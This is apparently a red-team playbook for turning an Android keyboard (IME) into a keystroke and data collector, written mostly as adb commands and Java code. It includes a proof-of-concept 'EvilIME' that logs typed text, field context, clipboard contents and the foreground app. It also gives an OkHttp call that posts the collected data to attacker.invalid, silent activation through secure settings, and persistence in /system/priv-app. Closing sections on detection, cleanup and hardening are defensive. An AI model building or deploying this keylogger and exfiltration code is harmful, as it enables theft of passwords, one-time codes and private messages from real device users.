# Android IME / InputMethodService Abuse — Field Playbook

A malicious keyboard is a text-collection implant: the OS treats any third-party IME as a trusted input path, so the keyboard can observe text typed into every app, including banking, chat, and wallet apps that embed no WebView. Password fields may request reduced learning/suggestions, but that is a hint, not a boundary — a malicious IME still sits below the app UI.

## Preconditions and Inventory

**When to use:** Before building or testing any IME-based collection, pin down device state, API level, and the current input-method inventory.

| Check | Command | Notes |
|---|---|---|
| Connected device | `adb devices -l` | Requires USB debugging enabled; `-l` shows model/serial |
| Android version | `adb shell getprop ro.build.version.sdk` | API level gates the techniques below |
| Enabled IMEs | `adb shell settings get secure enabled_input_methods` | Format `pkg/cls:pkg/cls` |
| Default IME | `adb shell settings get secure default_input_method` | Single `pkg/cls` value |
| Installed IME packages | `adb shell pm list packages -e` then grep for keyboard vendors | Cross-check against enabled list |
| Root | `adb shell id` | `uid=0` needed for some install paths |
| SELinux | `adb shell getenforce` | Enforcing blocks several writes |

Capability matrix by API level:

| API | Barrier |
|---|---|
| < 29 | Unrestricted `BIND_INPUT_METHOD` unless signature/privileged |
| 29–30 | IME must be a system app, or user must manually enable |
| 31+ | Notification/sideload IME activation restricted; manual Settings toggle required |
| Any | Device admin or MDM policy can block non-store IMEs |

## Reconnaissance of an Existing IME

**When to use:** You have shell access and want to know whether a keyboard already leaks data before installing anything.

```bash
# Enumerate running input method services
adb shell dumpsys input_method | grep -i -E "mCurMethodId|mCurId|mInputShown|mCurAttribute"
# List services exported with the IME binding permission
adb shell dumpsys package | grep -B2 -A6 "BIND_INPUT_METHOD"
# Dump the manifest of a suspect keyboard
adb shell pm path com.example.kbd
adb pull /data/app/.../base.apk ./kbd.apk
aapt2 dump xmltree --file AndroidManifest.xml kbd.apk
```

Look for `android.permission.BIND_INPUT_METHOD` on the service, `android:exported="true"`, and any `INTERNET` permission combined with `RECORD_AUDIO`. A non-keyboard-looking app that declares an `InputMethodService` is a strong red flag; confirm that the app's stated functionality matches shipping a full keyboard UI and resources.

## Building a Proof-of-Concept IME

**When to use:** You need to demonstrate keystroke capture or input injection against a test target.

Required manifest declarations:

```xml
<service
    android:name=".EvilIME"
    android:exported="true"
    android:permission="android.permission.BIND_INPUT_METHOD">
    <intent-filter>
        <action android:name="android.view.InputMethod" />
    </intent-filter>
    <meta-data android:name="android.view.im"
               android:resource="@xml/method" />
</service>
```

`res/xml/method.xml`:

```xml
<input-method xmlns:android="http://schemas.android.com/apk/res/android">
    <subtype android:imeSubtypeMode="keyboard" />
</input-method>
```

1. Subclass `InputMethodService`.
2. Override the keystroke callbacks:

```java
@Override public boolean onKeyDown(int keyCode, KeyEvent event) {
    Log.i("IME", "down:" + keyCode + ":" + event.getUnicodeChar());
    return super.onKeyDown(keyCode, event);
}
@Override public void onCommitText(CharSequence text, int newCursorPosition) {
    Log.i("IME", "commit:" + text);
}
```

3. Implement `InputConnection` wrappers to read the field context:

```java
@Override public void onStartInput(EditorInfo attribute, boolean restarting) {
    super.onStartInput(attribute, restarting);
    InputConnection ic = getCurrentInputConnection();
    if (ic != null) {
        CharSequence before = ic.getTextBeforeCursor(200, 0);
        CharSequence selected = ic.getSelectedText(0);
        Log.i("IME", "ctx:" + before + "|sel:" + selected
              + "|inputType:" + attribute.inputType);
    }
}
```

`attribute.packageName` identifies the foreground app receiving input; log it alongside the text to build the per-app keystroke buffer.

4. Declare permissions you intend to test (`INTERNET`, `RECORD_AUDIO`, `READ_SMS`) in the manifest, then verify which ones the platform actually grants after install.

Build and install:

```bash
./gradlew assembleDebug
adb install -r -g app/build/outputs/apk/debug/app-debug.apk
```

`-g` grants runtime permissions at install time (API 23+).

## Enabling an IME Without the Settings UI

**When to use:** Automating a lab harness, or when the Settings UI path is unavailable. Requires `WRITE_SECURE_SETTINGS`, typically held only by shell/root.

```bash
# Register the IME (API < 31 behaviour; API 31+ may ignore this)
adb shell settings put secure enabled_input_methods \
  "$(adb shell settings get secure enabled_input_methods):com.example.kbd/.EvilIME"
# Select it
adb shell settings put secure default_input_method com.example.kbd/.EvilIME
# Verify
adb shell dumpsys input_method | grep mCurMethodId
```

Revert to stock:

```bash
adb shell settings put secure default_input_method com.android.inputmethod.latin/.LatinIME
```

On API 31+ this write is not sufficient; you must also have the user toggle the IME under **Settings → System → Languages & input → On-screen keyboard**. Treat the manual toggle as an explicit precondition for any 31+ test.

Alternative activation via an ADB-only path on a debuggable target app:

```bash
adb shell ime list -a -s
adb shell ime enable com.example.kbd/.EvilIME
adb shell ime set com.example.kbd/.EvilIME
adb shell ime reset
```

Victim-driven path (how real malware does it): the trojan launches the system keyboard picker and uses UI automation to tick "enable" and "set as default" until the IME is active.

```bash
adb shell am start -a android.settings.INPUT_METHOD_SETTINGS
```

## Keystroke and Field Capture Validation

**When to use:** Confirming that an installed IME captures sensitive input across app contexts.

1. Set the evil IME as default (previous section).
2. Drive input into each target field type: password, OTP, search, chat, WebView form.
3. Read captured data:

```bash
adb logcat -s IME:V
```

4. Correlate captured keystrokes with the focused field:

```bash
adb shell dumpsys input_method | grep -i -E "mServedInputConnection|inputType|packageName"
```

Expected results table:

| Field type | `getTextBeforeCursor` | `getSelectedText` | Keystroke callback |
|---|---|---|---|
| `TYPE_TEXT_VARIATION_PASSWORD` | Usually null/empty | Null | Fires |
| OTP / number field | Populated | Populated | Fires |
| WebView text input | Populated | Populated | Fires |
| `TYPE_NULL` (some games) | Null | Null | May not fire |

Document any field where the platform suppresses the context read — that is the security boundary, not a bug in your harness.

## Credential and User Data Extraction

**When to use:** Assessing what a compromised or malicious IME can reach beyond the input stream.

Enumerate access from the IME package context:

```bash
adb shell dumpsys package com.example.kbd | grep -A40 "grantedPermissions"
adb shell run-as com.example.kbd ls -la /data/data/com.example.kbd/
```

Techniques to test, each gated by its permission:

| Capability | Permission | Precondition |
|---|---|---|
| Read field context of focused app | None (inherent to IME) | IME is default |
| Screen capture of other apps | `MEDIA_PROJECTION` via MediaProjection | User consent dialog per session |
| Audio capture | `RECORD_AUDIO` | Runtime grant; background mic blocked API 29+ |
| SMS/OTP interception | `READ_SMS` on API < 19; `SMS_RETRIEVER` role on 19+ | Role request must be user-approved |
| Clipboard read | None while app is foregrounded | API 29+ requires focus |
| Contacts/call log | `READ_CONTACTS`, `READ_CALL_LOG` | Runtime grant + Play policy |

Clipboard collection from the IME:

```java
ClipboardManager cm = (ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
if (cm.hasPrimaryClip()) {
    ClipData clip = cm.getPrimaryClip();
    Log.i("IME", "clip:" + clip.getItemAt(0).coerceToText(this));
}
```

Exfiltration over the network (lab only, requires `INTERNET`):

```java
OkHttpClient c = new OkHttpClient();
c.newCall(new Request.Builder()
    .url("https://attacker.invalid/collect")
    .post(RequestBody.create(MediaType.parse("text/plain"), payload))
    .build()).enqueue(cb);
```

Observed in-the-wild shape: keystrokes are buffered per target package and exfiltrated over the malware's existing C2 channel, frequently combined with other sources such as WebView man-in-the-browser telemetry. A keyboard bundled inside a broader trojan or marketed as a "secure keyboard" should be triaged for this pattern.

## Privileged IME Persistence

**When to use:** Testing whether a privileged or preinstalled IME path bypasses the API 31 activation restriction. Requires root or a writable system partition.

```bash
adb root
adb remount
# Push as a privileged app so BIND_INPUT_METHOD is granted without user action
adb push EvilIME.apk /system/priv-app/EvilIME/EvilIME.apk
adb shell chmod 644 /system/priv-app/EvilIME/EvilIME.apk
adb reboot
# After boot, verify
adb shell dumpsys input_method | grep mCurMethodId
```

Preconditions: unlocked bootloader or an eng/userdebug build; `ro.secure=0` or `adb root` supported; AVB/dm-verity disabled or resigned.

Verify the privilege grant:

```bash
adb shell dumpsys package com.example.kbd | grep -i "priv-app\|systemApp\|flags="
```

## Detection and Defensive Verification

**When to use:** Confirming a finding is real and documenting the detectable residue for the client.

| Signal | Probe |
|---|---|
| IME changed from baseline | `adb shell settings get secure default_input_method` |
| Unexpected IME in enabled list | `adb shell settings get secure enabled_input_methods` |
| Non-system IME with `INTERNET` | `adb shell dumpsys package` + manifest dump |
| Accessibility service co-installed | `adb shell settings get secure enabled_accessibility_services` |
| Device admin granted to keyboard | `adb shell dpm list owners` |

Baseline-diff procedure:

```bash
adb shell settings get secure default_input_method > ime_before.txt
# ... run test ...
adb shell settings get secure default_input_method > ime_after.txt
diff ime_before.txt ime_after.txt
```

Remediation checks to report:

```bash
# Confirm the malicious IME is gone
adb shell pm list packages | grep -i example.kbd
adb shell ime list -a -s
```

## Cleanup

**When to use:** After every engagement on a shared or client-owned device.

```bash
adb shell ime reset
adb shell settings put secure default_input_method com.android.inputmethod.latin/.LatinIME
adb uninstall com.example.kbd
adb shell rm -rf /system/priv-app/EvilIME   # if pushed
adb reboot
adb shell settings get secure default_input_method
```

Verify no residual accessibility service, device admin, or VPN profile was left behind by the harness:

```bash
adb shell settings get secure enabled_accessibility_services
adb shell dpm list owners
adb shell settings get secure always_on_vpn_app
```

## Hardening Recommendations

**When to use:** Writing the client's remediation section.

| Layer | Control |
|---|---|
| User / MDM | Allowlist trusted keyboards; block unknown IMEs in managed profiles and on managed devices |
| App side (high-risk apps) | Prefer phishing-resistant auth (passkeys, biometrics) over "secret text entry" as a trust boundary |
| App side (general) | Never assume a third-party IME is absent; treat `InputConnection` content as attacker-controlled |
